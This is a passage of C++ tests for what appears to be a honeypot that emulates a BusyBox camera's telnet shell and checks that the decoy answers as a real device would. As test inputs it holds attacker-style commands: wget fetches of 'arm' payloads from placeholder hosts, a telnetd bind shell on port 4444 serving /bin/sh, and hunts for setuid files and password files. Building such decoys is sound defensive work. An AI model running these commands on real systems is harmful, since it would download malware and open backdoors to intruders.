    EXPECT_NE(std::string::npos,
              run(shell, "ifconfig")
                  .find("inet addr:10.20.30.40  Bcast:10.20.30.255  Mask:255.255.255.0\n"));
    EXPECT_NE(
        std::string::npos,
        run(shell, "ip addr").find("    inet 10.20.30.40/24 brd 10.20.30.255 scope global eth0\n"));
    EXPECT_EQ("default via 10.20.30.1 dev eth0 \n10.20.30.0/24 dev eth0  src 10.20.30.40 \n",
              run(shell, "ip route"));
    EXPECT_EQ("8.8.8.8 via 10.20.30.1 dev eth0  src 10.20.30.40 \n    cache \n",
              run(shell, "ip route get 8.8.8.8"));
    // An address on the device's own /24 needs no gateway.
    EXPECT_EQ("10.20.30.99 dev eth0  src 10.20.30.40 \n    cache \n",
              run(shell, "ip route get 10.20.30.99"));
    const std::string netstat = run(shell, "netstat");
    EXPECT_NE(std::string::npos, netstat.find("10.20.30.40:23"));
    EXPECT_NE(std::string::npos, netstat.find("203.0.113.7:40000"));
    EXPECT_NE(std::string::npos, netstat.find("ESTABLISHED"));
    EXPECT_NE(std::string::npos, run(shell, "netstat -rn").find("0.0.0.0         10.20.30.1"));
    // /proc/net/route carries the gateway and the network in /proc hex.
    EXPECT_NE(std::string::npos,
              run(shell, "cat /proc/net/route").find("eth0\t00000000\t011E140A"));
    EXPECT_NE(std::string::npos,
              run(shell, "cat /proc/net/route").find("eth0\t001E140A\t00000000"));
}

TEST(TelnetDevice, NothingOfTheUbuntuHostLeaksFromTheStatusCommands) {
    Shell shell = make_session();
    for (const char* line : {"ps",
                             "top -b -n1",
                             "free",
                             "df",
                             "df -h",
                             "uptime",
                             "date",
                             "who",
                             "ifconfig",
                             "ip a",
                             "ip r",
                             "netstat -an",
                             "netstat -rn"}) {
        const std::string out = run(shell, line);
        for (const char* host : {"ens3",
                                 "10.0.3.14",
                                 "systemd",
                                 "srv-web",
                                 "postgres",
                                 "nginx",
                                 "sshd",
                                 "UTC 2026",
                                 "/dev/vda"}) {
            EXPECT_EQ(std::string::npos, out.find(host)) << line << " shows " << host;
        }
    }
}

}  // namespace

TEST(TelnetDevice, FindWalksTheCameraAsBusyboxFindDoes) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "find /etc/init.d"), "/etc/init.d\n/etc/init.d/rcS\n");
    EXPECT_EQ(run(shell, "find / -name passwd -o -name shadow"), "/etc/passwd\n");
    EXPECT_EQ(run(shell, "cd /etc && find -name hosts"), "./hosts\n");
    EXPECT_EQ(run(shell, "find /etc -mindepth 1 -maxdepth 1 -type d"), "/etc/init.d\n");
    EXPECT_EQ(run(shell, "find /var -depth"), "/var/log\n/var/run\n/var/tmp\n/var\n");
    EXPECT_EQ(run(shell, "find / \\( -name hosts -o -name TZ \\) -print"), "/etc/TZ\n/etc/hosts\n");
    // -xdev prints a mount point and stays out of it.
    const std::string xdev = run(shell, "find / -xdev -type d");
    EXPECT_NE(xdev.find("\n/usr\n"), std::string::npos);
    EXPECT_EQ(xdev.find("/usr/bin"), std::string::npos);
    EXPECT_EQ(run(shell, "find /nope /etc/hosts; echo $?"),
              "/etc/hosts\nfind: /nope: No such file or directory\n1\n");
}

TEST(TelnetDevice, FindRefusesWhatItDoesNotKnow) {
    auto shell = make_session();
    const std::string unknown = run(shell, "find /tmp -foo; echo $?");
    EXPECT_TRUE(unknown.starts_with("find: unrecognized: -foo\nBusyBox v1.19.4")) << unknown;
    EXPECT_TRUE(
        unknown.ends_with("-delete\t\tDelete current file/directory. Turns on -depth "
                          "option\n\n1\n"))
        << unknown;
    EXPECT_EQ(run(shell, "find /etc -name; echo $?"), "find: -name requires an argument\n1\n");
    EXPECT_EQ(run(shell, "find /etc -type q; echo $?"),
              "find: invalid argument 'q' to '-type'\n1\n");
    EXPECT_EQ(run(shell, "mkdir /var/zz; touch /var/zz/f; find /var/zz -delete; ls /var"),
              "log  run  tmp\n");
}

// find -size counts in blocks of the unit given (512 by default), -type
// tells links from files, and -name takes a glob: the three primaries
// bots use to size up a binary before fetching it.
TEST(TelnetDevice, FindSizesTypesAndNames) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "find /usr/bin -size +5000k"), "/usr/bin/Sofia\n");
    EXPECT_EQ(run(shell, "find /bin -size 835k"), "/bin/busybox\n");
    EXPECT_EQ(run(shell, "find /usr/bin -type f"),
              "/usr/bin/Sofia\n/usr/bin/curl\n/usr/bin/dvrHelper\n");
    EXPECT_EQ(run(shell, "find /usr/bin -type l -name 'a*'"), "/usr/bin/awk\n");
    EXPECT_EQ(run(shell, "find /usr/bin -type l -name 's*'"),
              "/usr/bin/seq\n/usr/bin/sha256sum\n/usr/bin/sort\n/usr/bin/stat\n");
    EXPECT_EQ(run(shell, "find / -name 'rcS'"), "/etc/init.d/rcS\n");
    EXPECT_EQ(run(shell, "find /etc -maxdepth 0"), "/etc\n");
    EXPECT_EQ(run(shell, "find /usr/bin -type f -size +1c -size -200000c"),
              "/usr/bin/curl\n/usr/bin/dvrHelper\n");
}

TEST(TelnetDevice, DuAndRmdirAnswerInBusyboxWords) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "du -sh /usr/bin/Sofia"), "5.4M\t/usr/bin/Sofia\n");
    EXPECT_EQ(run(shell, "du -a /etc/init.d"), "1\t/etc/init.d/rcS\n1\t/etc/init.d\n");
    EXPECT_EQ(run(shell, "du nope; echo $?"), "du: nope: No such file or directory\n1\n");
    EXPECT_EQ(run(shell, "mkdir -p /var/tmp/a/b; rmdir -p /var/tmp/a/b; echo $?; ls /var"),
              "rmdir: '/var': Device or resource busy\n1\nlog  run\n");
    EXPECT_EQ(run(shell, "rmdir /nope /etc/passwd /; echo $?"),
              "rmdir: '/nope': No such file or directory\n"
              "rmdir: '/etc/passwd': Not a directory\n"
              "rmdir: '/': Device or resource busy\n1\n");
    EXPECT_EQ(run(shell, "mkdir /var/x; touch /var/x/f; rmdir /var/x"),
              "rmdir: '/var/x': Directory not empty\n");
}

// du -s/-c/-d and the invalid-number error: the summary is one line, the
// total is a line of its own, and a depth limit prints only down to it.
TEST(TelnetDevice, DuSummarisesCountsAndRefuses) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "du -s /usr/bin/Sofia"), "5481\t/usr/bin/Sofia\n");
    EXPECT_EQ(run(shell, "du -c /etc/init.d"), "1\t/etc/init.d\n1\ttotal\n");
    EXPECT_EQ(run(shell, "du -m /usr/bin/Sofia"), "5\t/usr/bin/Sofia\n");
    EXPECT_EQ(run(shell, "du /etc/hosts"), "1\t/etc/hosts\n");
    const auto depth = lines_of(run(shell, "du -d 0 /etc"));
    ASSERT_EQ(depth.size(), 1U);
    EXPECT_TRUE(depth.front().ends_with("\t/etc")) << depth.front();
    EXPECT_EQ(run(shell, "du -d x /etc; echo $?"), "du: invalid number 'x'\n1\n");
}

// Mount failures name the reason the kernel would give: a missing
// device, a type the camera has no driver for, a file where a directory
// belongs, a block device where a directory does not.
TEST(TelnetDevice, MountRefusesWhatItCannotMount) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "mount -t jffs2 /nope /mnt; echo $?"),
              "mount: mounting /nope on /mnt failed: No such file or directory\n255\n");
    EXPECT_EQ(run(shell, "mount -t ext4 /dev/mtdblock0 /mnt; echo $?"),
              "mount: mounting /dev/mtdblock0 on /mnt failed: No such device\n255\n");
    EXPECT_EQ(run(shell, "mount -t jffs2 /dev/mtdblock0 /mnt; echo $?"),
              "mount: mounting /dev/mtdblock0 on /mnt failed: Invalid argument\n255\n");
    EXPECT_EQ(run(shell, "mount -t tmpfs tmpfs /etc/hosts; echo $?"),
              "mount: mounting tmpfs on /etc/hosts failed: Not a directory\n255\n");
    EXPECT_EQ(run(shell, "mount -t tmpfs tmpfs /nope; echo $?"),
              "mount: mounting tmpfs on /nope failed: No such file or directory\n255\n");
}

TEST(TelnetDevice, MountReadsAndWritesProcMounts) {
    auto shell = make_session();
    const auto listing = lines_of(run(shell, "mount"));
    ASSERT_FALSE(listing.empty());
    EXPECT_EQ(listing.front(), "rootfs on / type rootfs (rw)");
    EXPECT_EQ(run(shell, "mount -t tmpfs"),
              "tmpfs on /dev type tmpfs (rw,relatime)\n"
              "tmpfs on /var type tmpfs (rw,relatime,size=8192k)\n");
    // cramfs cannot be remounted read-write: the kernel refuses it.
    EXPECT_EQ(run(shell, "mount -o remount,rw /; echo $?"),
              "mount: mounting /dev/root on / failed: Read-only file system\n255\n");
    EXPECT_EQ(run(shell, "mount -t tmpfs tmpfs /mnt; grep ' /mnt ' /proc/mounts"),
              "tmpfs /mnt tmpfs rw,relatime 0 0\n");
    EXPECT_EQ(run(shell, "mount /dev/mtdblock5 /mnt; echo $?"),
              "mount: mounting /dev/mtdblock5 on /mnt failed: Device or resource busy\n255\n");
    EXPECT_EQ(run(shell, "mount foo; echo $?"), "mount: can't find foo in /etc/fstab\n1\n");
}

// M20: a remount validates the device and type it names, and applies
// the ro/rw it asks for instead of reporting success and changing nothing.
TEST(TelnetDevice, RemountValidatesAndAppliesReadOnly) {
    Shell shell = make_session();
    // A device that is not the one mounted there is refused.
    EXPECT_EQ(run(shell, "mount -o remount,rw /dev/mtdblock2 /mnt/mtd; echo $?"),
              "mount: mounting /dev/mtdblock2 on /mnt/mtd failed: Invalid argument\n255\n");
    // So is a type that is not the one mounted there.
    EXPECT_EQ(run(shell, "mount -o remount,rw -t cramfs /dev/mtdblock5 /mnt/mtd; echo $?"),
              "mount: mounting /dev/mtdblock5 on /mnt/mtd failed: Invalid argument\n255\n");
    // Off a mount point it still fails.
    EXPECT_EQ(run(shell, "mount -o remount,rw /dev/mtdblock5 /mnt; echo $?"),
              "mount: mounting /dev/mtdblock5 on /mnt failed: Invalid argument\n255\n");
    // ro applies to the jffs2 there, and a write then fails; rw puts it back.
    EXPECT_EQ(run(shell, "mount -o remount,ro /mnt/mtd; echo $?"), "0\n");
    EXPECT_EQ(run(shell, "grep ' /mnt/mtd ' /proc/mounts"),
              "/dev/mtdblock5 /mnt/mtd jffs2 ro,relatime 0 0\n");
    EXPECT_EQ(run(shell, "echo x > /mnt/mtd/x; echo $?"),
              "-sh: can't create /mnt/mtd/x: Read-only file system\n1\n");
    EXPECT_EQ(run(shell, "mount -o remount,rw /mnt/mtd; echo $?"), "0\n");
    EXPECT_EQ(run(shell, "grep ' /mnt/mtd ' /proc/mounts"),
              "/dev/mtdblock5 /mnt/mtd jffs2 rw,relatime 0 0\n");
    // A tmpfs keeps its other options when only ro/rw changes.
    EXPECT_EQ(run(shell, "mount -o remount,ro /var; grep ' /var ' /proc/mounts"),
              "tmpfs /var tmpfs ro,relatime,size=8192k 0 0\n");
}

// telnetd in the foreground reports what the bind would report: a port
// number outside the range, a port already taken, and nothing at all for
// the inetd mode, which has no socket of its own.
TEST(TelnetDevice, TelnetdForegroundRefusals) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "telnetd -F -p 99999; echo $?"),
              "telnetd: number 99999 is not in 0..65535 range\n1\n");
    EXPECT_EQ(run(shell, "telnetd -F -p 23; echo $?"),
              "telnetd: bind: Address already in use\n1\n");
    EXPECT_EQ(run(shell, "telnetd -i; echo $?"), "0\n");
    EXPECT_EQ(run(shell, "telnetd -F -p 1023; echo $?"), "0\n");
}

// L16: an unknown option is an error with the usage, as top and who do
// for theirs, and the usage's own -K and -S are accepted. They stay
// without effect: -K needs a login under the fake daemon to close on,
// and -S needs a syslog sink and a connection to log, and the daemon
// has neither (see telnetd_letter).
TEST(TelnetDevice, TelnetdRefusesUnknownOptions) {
    Shell shell = make_session();
    const std::string bad = run(shell, "telnetd -z; echo $?");
    EXPECT_TRUE(bad.starts_with("telnetd: invalid option -- 'z'\nBusyBox v1.19.4")) << bad;
    EXPECT_NE(std::string::npos, bad.find("Usage: telnetd [OPTIONS]\n"));
    EXPECT_NE(std::string::npos, bad.find("\n1\n"));
    EXPECT_EQ(run(shell, "telnetd -K -S; echo $?"), "0\n");
}

TEST(TelnetDevice, InitAndTelnetdAreTheDaemonsTheyAre) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "init; echo $?"), "init: must be run as PID 1\n1\n");
    EXPECT_EQ(run(shell, "init -q; echo $?"), "0\n");
    // Without -F telnetd is a daemon before it binds, and logs to syslog.
    EXPECT_EQ(run(shell, "telnetd -p 4444 -l /bin/sh; echo $?"), "0\n");
    EXPECT_EQ(run(shell, "telnetd -F; echo $?"), "telnetd: bind: Address already in use\n1\n");
    EXPECT_EQ(run(shell, "telnetd -F -p 34567; echo $?"),
              "telnetd: bind: Address already in use\n1\n");
    EXPECT_EQ(run(shell, "telnetd -F -p x; echo $?"), "telnetd: invalid number 'x'\n1\n");
    // Past the device's eight daemons a foreground start reports the failure.
    for (int port = 41000; port < 41010; ++port) {
        (void)run(shell, "telnetd -p " + std::to_string(port));
    }
    EXPECT_EQ(run(shell, "telnetd -F -p 42000; echo $?"),
              "telnetd: socket: Too many open files\n1\n");
}

TEST(TelnetDevice, PsRunsWhatRcSAndInittabStart) {
    auto shell = make_session();
    const std::string ps = run(shell, "ps");
    // inittab respawns a shell on the console, and rcS starts telnetd and
    // dvrHelper with the arguments it gives them.
    EXPECT_NE(ps.find("   63 root      1240 S    -sh\n"), std::string::npos) << ps;
    EXPECT_NE(run(shell,
                  "grep -c 'dvrHelper /lib/modules /usr/bin/Sofia 127.0.0.1 9578 1 &' "
                  "/etc/init.d/rcS"),
              "0\n");
    EXPECT_EQ(run(shell, "tr '\\0' ' ' </proc/409/cmdline"),
              "dvrHelper /lib/modules /usr/bin/Sofia 127.0.0.1 9578 1 ");
    EXPECT_EQ(run(shell, "cut -d' ' -f7 /proc/63/stat"), "52288\n");
    EXPECT_EQ(run(shell, "grep -c respawn:-/bin/sh /etc/inittab"), "1\n");
}

TEST(TelnetDevice, ReviewFindingsAnswerAsTheCamera) {
    auto shell = make_session();
    // A bot looks for setuid files with a symbolic mode.
    EXPECT_EQ(run(shell, "find /bin/busybox -perm -u=r,o=x"), "/bin/busybox\n");
    EXPECT_EQ(run(shell, "find /bin/busybox -perm -u=s; echo $?"), "0\n");
    EXPECT_EQ(run(shell, "find /etc -perm -9; echo $?"), "find: invalid mode: 9\n1\n");
    EXPECT_EQ(run(shell, "find /etc -maxdepth 0 -perm +0"), "");
    // Every firmware file dates from its build in 2018: none is new.
    EXPECT_EQ(run(shell, "find /bin -mmin -5000"), "");
    EXPECT_EQ(run(shell, "find /bin -mtime -5000 | head -n1"), "/bin\n");
    EXPECT_NE(run(shell, "ls -l /bin/ls").find("Nov 15  2018 /bin/ls -> busybox"),
              std::string::npos);
    EXPECT_EQ(run(shell, "find /etc/init.d !"), "/etc/init.d\n/etc/init.d/rcS\n");
    EXPECT_EQ(run(shell, "find /etc/init.d -o"), "/etc/init.d\n/etc/init.d/rcS\n");
    EXPECT_EQ(run(shell, "find /etc \\( -name x; echo $?"), "find: unpaired '('\n1\n");
    EXPECT_EQ(run(shell, "find /etc -user nobodyx; echo $?"), "find: unknown user nobodyx\n1\n");
    EXPECT_EQ(run(shell, "find /etc -group nogroupx; echo $?"),
              "find: unknown group nogroupx\n1\n");
    EXPECT_EQ(run(shell, "find /etc/TZ -user root -group 0"), "/etc/TZ\n");
    EXPECT_EQ(run(shell, "mkdir /var/a; rmdir /var/a/.; echo $?; rmdir /var/a/..; echo $?"),
              "rmdir: '/var/a/.': Invalid argument\n1\n"
              "rmdir: '/var/a/..': Directory not empty\n1\n");
    EXPECT_TRUE(run(shell, "du -d; echo $?")
                    .starts_with("du: option requires an argument -- 'd'\nBusyBox v1.19.4"));
    EXPECT_EQ(run(shell, "telnetd -F -p 70000; echo $?"),
              "telnetd: number 70000 is not in 0..65535 range\n1\n");
    EXPECT_EQ(run(shell, "enable; echo $?"), "-sh: enable: not found\n127\n");
    // A long chain of ! stops at a depth limit, never at the end of the stack.
    EXPECT_EQ(run(shell,
                  "a=; i=0; while [ $i -lt 300 ]; do a=\"$a !\"; i=$((i+1)); done; "
                  "find /etc $a -name x; echo $?"),
              "find: expression nests too deeply\n1\n");
}

TEST(TelnetDevice, KillRemovesTheDaemonAndItsListener) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "telnetd -p 4444"), "");
    ASSERT_EQ(1U, shell.context().daemons.size());
    const auto pid = std::to_string(shell.context().daemons.front().pid);
    EXPECT_EQ(run(shell, "kill -0 " + pid), "");
    EXPECT_TRUE(shell.context().vfs.is_directory("/proc/" + pid));
    EXPECT_EQ(run(shell, "kill " + pid), "");
    EXPECT_FALSE(shell.context().vfs.is_directory("/proc/" + pid));
    EXPECT_TRUE(shell.context().daemons.empty());
    EXPECT_EQ(run(shell, "netstat -ltn").find("0.0.0.0:4444"), std::string::npos);
}

TEST(TelnetDevice, StartedTelnetdListensAndRuns) {
    auto shell = make_session();
    EXPECT_EQ(run(shell, "telnetd -l /bin/sh -p 4444; echo $?"), "0\n");
    EXPECT_NE(run(shell, "netstat -ltn").find("0.0.0.0:4444"), std::string::npos);
    // Its line sits by the kernel's hash, port & 31, after 23's.
    const std::string tcp = run(shell, "cut -c1-19 /proc/net/tcp");
    EXPECT_NE(tcp.find("   4: 00000000:0017\n   5: 00000000:115C\n"), std::string::npos) << tcp;
    EXPECT_NE(run(shell, "ps").find(" S    telnetd -l /bin/sh -p 4444\n"), std::string::npos);
    // A second server on the same port cannot bind.
    EXPECT_EQ(run(shell, "telnetd -F -p 4444; echo $?"),
              "telnetd: bind: Address already in use\n1\n");
    EXPECT_EQ(run(shell, "telnetd -F -p 5555; echo $?"), "0\n");
    EXPECT_NE(run(shell, "netstat -ltn").find("0.0.0.0:5555"), std::string::npos);
    // A daemon that cannot bind dies in silence and leaves no listener.
    EXPECT_EQ(run(shell, "telnetd -p 80; netstat -ltn | grep -c ':80 '"), "1\n");
}

TEST(TelnetDevice, MountWritesNamesAndOptionsAsTheKernel) {
    auto shell = make_session();
    EXPECT_EQ(run(shell,
                  "mkdir '/var/a b'; mount -t tmpfs -o size=1m none '/var/a b'; "
                  "tail -n 1 /proc/mounts"),
              "none /var/a\\040b tmpfs rw,relatime,size=1024k 0 0\n");
    EXPECT_EQ(run(shell,
                  "mkdir /var/c; mount -t tmpfs -o ro,size=8388608 x /var/c; "
                  "tail -n 1 /proc/mounts"),
              "x /var/c tmpfs ro,relatime,size=8192k 0 0\n");
}

TEST(TelnetDevice, DfShowsATmpfsTheSessionMounted) {
    auto shell = make_session();
    // The kernel's default size and an explicit one, the second under a
    // name with a space that /proc/mounts escapes and df shows unescaped.
    EXPECT_EQ(run(shell, "mkdir /var/t; mount -t tmpfs t /var/t; df | grep -c ' /var/t$'"), "1\n");
    // Half the RAM in whole pages, the same as /dev.
    EXPECT_NE(std::string::npos, run(shell, "df /var/t").find(" 18292 "));
    EXPECT_NE(std::string::npos,
              run(shell, "mkdir '/var/a b'; mount -t tmpfs -o size=1m none '/var/a b'; df")
                  .find(" 1024         0      1024   0% /var/a b\n"));
}

TEST(TelnetDevice, DfShowsAnUnknownFlashMountAndKeepsZeroBlockMountsHidden) {
    auto shell = make_session();
    // A proc mount the session made has no blocks on a real camera
    // either: df leaves it out, and df <path> shows its zeros.
    EXPECT_EQ(run(shell, "mount -t proc proc /mnt; echo $?"), "0\n");
    EXPECT_EQ(run(shell, "df | grep -c proc"), "0\n");
    const auto proc_line = run(shell, "df /mnt");
    EXPECT_NE(proc_line.find("proc"), std::string::npos) << proc_line;
    EXPECT_NE(proc_line.find("   0% /mnt"), std::string::npos) << proc_line;
    // A flash partition mounted where the table does not know it takes
    // its size from /proc/mtd: mtd0 is 256 KiB, and /var/mnt is empty.
    auto other = make_session();
    EXPECT_EQ(run(other, "mkdir /var/mnt; echo $?"), "0\n");
    const auto mounts = run(other, "cat /proc/mounts");
    other.context().vfs.set_generated("/proc/mounts",
                                      mounts + "/dev/mtdblock0 /var/mnt jffs2 rw,relatime 0 0\n");
    EXPECT_EQ(run(other, "df | grep -c ' /var/mnt$'"), "1\n");
    EXPECT_EQ("/dev/mtdblock0             256         0       256   0% /var/mnt\n",
              run(other, "df /var/mnt | tail -n1"));
}

// M42: the camera's own pseudo-filesystems report zero blocks because
// that is what statfs() gives for them on a real kernel, not because
// the table forgot them: df hides them without -a and shows the zeros
// by path, as a live Linux df does for /proc, /sys and /dev/pts.
TEST(TelnetDevice, DfShowsZeroBlocksForThePseudoFilesystems) {
    Shell shell = make_session();
    EXPECT_EQ(run(shell, "df | grep -c proc"), "0\n");
    EXPECT_EQ(run(shell, "df | grep -c sysfs"), "0\n");
    EXPECT_EQ(run(shell, "df | grep -c devpts"), "0\n");
    EXPECT_EQ("proc                         0         0         0   0% /proc\n",
              run(shell, "df /proc | tail -n1"));
    EXPECT_EQ("sysfs                        0         0         0   0% /sys\n",
              run(shell, "df /sys | tail -n1"));
    EXPECT_EQ("devpts                       0         0         0   0% /dev/pts\n",
              run(shell, "df /dev/pts | tail -n1"));
    EXPECT_EQ(run(shell, "df -a | grep -c proc"), "1\n");
    EXPECT_EQ(run(shell, "df -a | grep -c sysfs"), "1\n");
    EXPECT_EQ(run(shell, "df -a | grep -c devpts"), "1\n");
}

TEST(TelnetDevice, FindRejectsExec) {
    auto shell = make_session();
    EXPECT_EQ("find: unrecognized: -exec\n", run(shell, "find /tmp -exec echo {} \\;"));
}

TEST(TelnetDevice, FindDeleteReportsWhatItCannotRemove) {
    auto shell = make_session();
    const std::string proc = run(shell, "find /proc/1 -delete; echo $?");
    EXPECT_NE(proc.find("find: /proc/1/exe: Operation not permitted\n"), std::string::npos) << proc;
    EXPECT_TRUE(proc.ends_with("find: /proc/1: Operation not permitted\n0\n")) << proc;
    // A link goes, and what it points to stays.
    EXPECT_EQ(run(shell,
                  "ln -s /bin/busybox /var/l; find /var/l -delete; ls /var; "
                  "ls /bin/busybox"),
              "log  run  tmp\n/bin/busybox\n");
}

// M14: in depth-first mode -prune used to be decided after the descent,
// so it never stopped one. -type d -prune prunes every directory it
// meets, so only the start is listed; the pruned directory is still
// listed itself, but nothing under it is.
TEST(TelnetDevice, FindDepthPruneSkipsThePrunedDirectory) {
    Shell shell = make_session();
    (void)run(shell, "mkdir -p /var/prune/sub; touch /var/prune/sub/f");
    EXPECT_EQ("/var/prune\n", run(shell, "find /var/prune -depth -type d -prune"));
    EXPECT_EQ("/var/prune\n", run(shell, "find /var/prune -type d -prune"));
}

// M14: -delete implies -depth, so the same prune must hold the deletion
// back: the directory is doomed but not empty, so it and its children stay.
TEST(TelnetDevice, FindDeletePruneDeletesNothingUnderThePrunedDirectory) {
    Shell shell = make_session();
    (void)run(shell, "mkdir -p /var/prune/sub; touch /var/prune/sub/f");
    const std::string out = run(shell, "find /var/prune -delete -prune; echo $?");
    EXPECT_NE(out.find("find: /var/prune: Directory not empty\n"), std::string::npos) << out;
    EXPECT_EQ("/var/prune/sub/f\n", run(shell, "find /var/prune -name f"));
}

// L19: find and du used to stop at the pipe cap in silence, status 0.
// A hundred files with long names push both past kMaxPipeBytes. The
// session is not interactive, as an exec request is not, so stderr stays
// its own stream: in an interactive session the shell merges it after
// stdout, and stdout already fills the same 64 KiB cap.
TEST(TelnetDevice, FindAndDuReportWhenThePipeCapCutsThemShort) {
    ShellContext context;
    context.persona = Persona::Busybox;
    context.cwd = "/";
    context.hostname = "LocalHost";
    context.local_port = 23;
    context.client_address = "203.0.113.7";
    context.client_port = 40000;
    context.vfs = device_files();
    context.interactive = false;
    arapuca::telnet::start_device_session(context);
    Shell shell(registry(), std::move(context));
    for (int i = 0; i < 100; ++i) {
        const std::string name = "/var/" + std::string(700, 'a') + std::to_string(i);
        ASSERT_EQ(arapuca::ssh::Vfs::WriteResult::Ok,
                  shell.context().vfs.write_file(name, "", false));
    }
    const auto found = shell.execute("find /var");
    EXPECT_EQ(1, found.status);
    EXPECT_NE(std::string::npos, found.error.find("find: output truncated: too much output\n"))
        << found.error;
    const auto sized = shell.execute("du -a /var");
    EXPECT_EQ(1, sized.status);
    EXPECT_NE(std::string::npos, sized.error.find("du: output truncated: too much output\n"))
        << sized.error;
}

TEST(TelnetDevice, WgetFailuresAndNamesAnswerAsBusyBox) {
    auto shell = make_session();
    // A save that cannot happen is not a DNS failure.
    const std::string save =
        run(shell, "cd /tmp; wget http://203.0.113.9/x/arm -O /no/dir/arm 2>&1; echo $?");
    EXPECT_NE(save.find("wget: can't open '/no/dir/arm': No such file or directory"),
              std::string::npos)
        << save;
    EXPECT_EQ(save.find("bad address"), std::string::npos) << save;
    // A name that does not resolve still is.
    const std::string dns = run(shell, "wget http://no-such-host.invalid/arm 2>&1; echo $?");
    EXPECT_NE(dns.find("wget: bad address 'no-such-host.invalid'"), std::string::npos) << dns;
    // Query and fragment are not part of the file name.
    const std::string queried =
        run(shell, "cd /tmp; wget 'http://203.0.113.9/x/payload.arm?arch=arm#v2' 2>&1; ls");
    EXPECT_NE(queried.find("payload.arm"), std::string::npos) << queried;
    EXPECT_EQ(queried.find("payload.arm?"), std::string::npos) << queried;
    // A long name is shown whole in the progress line.
    const std::string long_name = "a-very-long-payload-name.arm";
    const std::string fetched =
        run(shell, "cd /tmp; wget http://203.0.113.9/x/" + long_name + " 2>&1");
    EXPECT_NE(fetched.find(long_name + " 100%"), std::string::npos) << fetched;
    // An IPv6 literal with a port connects and saves.
    const std::string v6 =
        run(shell, "cd /tmp; wget 'http://[2001:db8::1]:8080/x/v6.arm' 2>&1; ls v6.arm");
    EXPECT_EQ(v6.find("bad address"), std::string::npos) << v6;
    EXPECT_NE(v6.find("v6.arm"), std::string::npos) << v6;
    // BusyBox stat: quoted name, no Birth line, its own usage.
    const std::string stat = run(shell, "stat /bin/busybox");
    EXPECT_NE(stat.find("File: '/bin/busybox'"), std::string::npos) << stat;
    EXPECT_EQ(stat.find("Birth:"), std::string::npos) << stat;
    EXPECT_NE(run(shell, "stat --help 2>&1").find("Usage: stat"), std::string::npos);
    EXPECT_EQ(run(shell, "stat --help 2>&1").find("GNU"), std::string::npos);
}

TEST(TelnetDevice, AuditFindingsAnswerAsTheCamera) {
    auto shell = make_session();
    // BusyBox wget: no date, no resolver, the port the URL names.
    const std::string fetched =
        run(shell, "cd /tmp; wget http://203.0.113.9:9982/x/a.arm -O ds 2>&1");
    std::smatch bar;
    ASSERT_TRUE(
        std::regex_match(fetched,
                         bar,
                         std::regex("Connecting to 203\\.0\\.113\\.9 \\(203\\.0\\.113\\.9:9982\\)\n"
                                    "ds {19}100% \\|\\*{31}\\| +([0-9]+)   0:00:00 ETA\n")))
        << fetched;
    EXPECT_EQ(run(shell, "wget -q http://203.0.113.9/q 2>&1; echo $?"), "0\n");
    // The file is as long as wget said, and dated by the camera's clock.
    const std::string listing = run(shell, "ls -l /tmp/ds");
    EXPECT_NE(listing.find(" " + bar[1].str() + " "), std::string::npos) << listing;
    EXPECT_EQ(listing.find("Nov  2 14:30"), std::string::npos) << listing;
    EXPECT_NE(run(shell, "ls -ld /").find(" Nov 15  2018 /\n"), std::string::npos);
    // dd as BusyBox builds it, without GNU's third line.
    EXPECT_EQ(run(shell, "dd bs=52 count=1 if=/bin/busybox of=/dev/null 2>&1"),
              "1+0 records in\n1+0 records out\n");
    EXPECT_EQ(run(shell, "crontab -l; echo $?"),
              "crontab: can't change directory to '/var/spool/cron/crontabs': No such file or "
              "directory\n1\n");
    EXPECT_EQ(run(shell, "ulimit -a | head -n 2"),
              "-f: file size (blocks)             unlimited\n"
              "-t: cpu time (seconds)             unlimited\n");
    // The login shell is telnetd's child; a shell it starts is its own.
    // $PPID is the session's parent_pid, not a literal: 61 is telnetd's
    // pid on this camera, and the session says so through parent_pid.
    EXPECT_EQ(run(shell, "echo $PPID; sh -c 'echo $PPID' | grep -c \"^$$\\$\""), "61\n1\n");
    EXPECT_EQ(std::to_string(shell.context().parent_pid) + "\n", run(shell, "echo $PPID"));
    const std::string set = run(shell, "set");
    EXPECT_NE(set.find("IFS=' \t\n'\n"), std::string::npos) << set;
    EXPECT_NE(set.find("PS1='\\w \\$ '\n"), std::string::npos) << set;
    EXPECT_NE(set.find("HOME='/'\n"), std::string::npos) << set;
}

TEST(TelnetDevice, AshAnnouncesABackgroundJob) {
    auto shell = make_session();
    const auto started = shell.execute("sleep 5 &");
    EXPECT_EQ(started.status, 0);
    EXPECT_TRUE(started.output.starts_with("[1] ")) << started.output;
}

TEST(TelnetDevice, ProcSelfIsALinkToTheReadersOwnProcess) {
    Shell shell = make_session();
    const std::string shell_pid = run(shell, "echo $$");
    // Between commands it is the shell; inside one, the command itself.
    EXPECT_NE(std::string::npos, run(shell, "ls -l /proc/self").find("/proc/self -> "));
    EXPECT_EQ("cat\n", run(shell, "cat /proc/self/comm"));
    const std::string status = run(shell, "cat /proc/self/status");
    EXPECT_NE(std::string::npos, status.find("Name:\tcat\n"));
    EXPECT_NE(std::string::npos,
              status.find("PPid:\t" + shell_pid.substr(0, shell_pid.size() - 1)));
    // The same files as any process: stat and cmdline exist too.
    EXPECT_NE(std::string::npos, run(shell, "cat /proc/self/stat").find("(cat) R"));
    EXPECT_EQ(0, shell.execute("cat /proc/self/cmdline").status);
}

TEST(TelnetDevice, TheReadOnlyRootRefusesWritesEvenToRoot) {
    Shell shell = make_session();
    // / is cramfs, mounted ro: a write there is EROFS, root or not, and a
    // remount does not change that. /var is tmpfs and takes the write.
    EXPECT_EQ(run(shell, "echo x > /etc/x; echo $?"),
              "-sh: can't create /etc/x: Read-only file system\n1\n");
    EXPECT_EQ(run(shell, "mount -o remount,rw /; echo x > /etc/x; echo $?"),
              "mount: mounting /dev/root on / failed: Read-only file system\n"
              "-sh: can't create /etc/x: Read-only file system\n1\n");
    EXPECT_EQ(run(shell, "mkdir /new; echo $?"),
              "mkdir: can't create directory '/new': Read-only file system\n1\n");
    // A missing directory is still ENOENT: the kernel looks it up first.
